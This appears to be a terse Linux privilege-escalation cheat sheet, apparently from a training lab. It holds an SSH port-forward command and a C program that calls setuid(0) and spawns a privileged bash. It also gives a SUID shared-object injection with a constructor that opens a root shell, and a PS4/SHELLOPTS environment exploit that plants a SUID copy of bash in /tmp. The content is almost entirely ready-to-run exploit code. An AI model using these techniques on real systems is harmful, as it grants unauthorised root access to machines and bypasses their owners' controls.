## SSH Tunnel
ssh -L 10000:localhost:10000 user@host_or_ip

## Simple c service.c
     gcc -o service /home/user/tools/suid/service.c
#### code
     int main() {
             setuid(0);
             system("/bin/bash -p");
     
###  SUID / SGID Executables - Shared Object Injection
strace /usr/local/bin/suid-so 2>&1 | grep -iE "open|access|no such file"  
gcc -shared -fPIC -o /home/user/.config/libcalc.so /home/user/tools/suid/libcalc.c

#### the file
     #include <stdio.h>
     #include <stdlib.h>
     
     static void inject() __attribute__((constructor));
     void inject() {
             setuid(0);
             system("/bin/bash -p");
      }

### exploit using PS4
     env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash)' /usr/local/bin/suid-env2
     /tmp/rootbash -p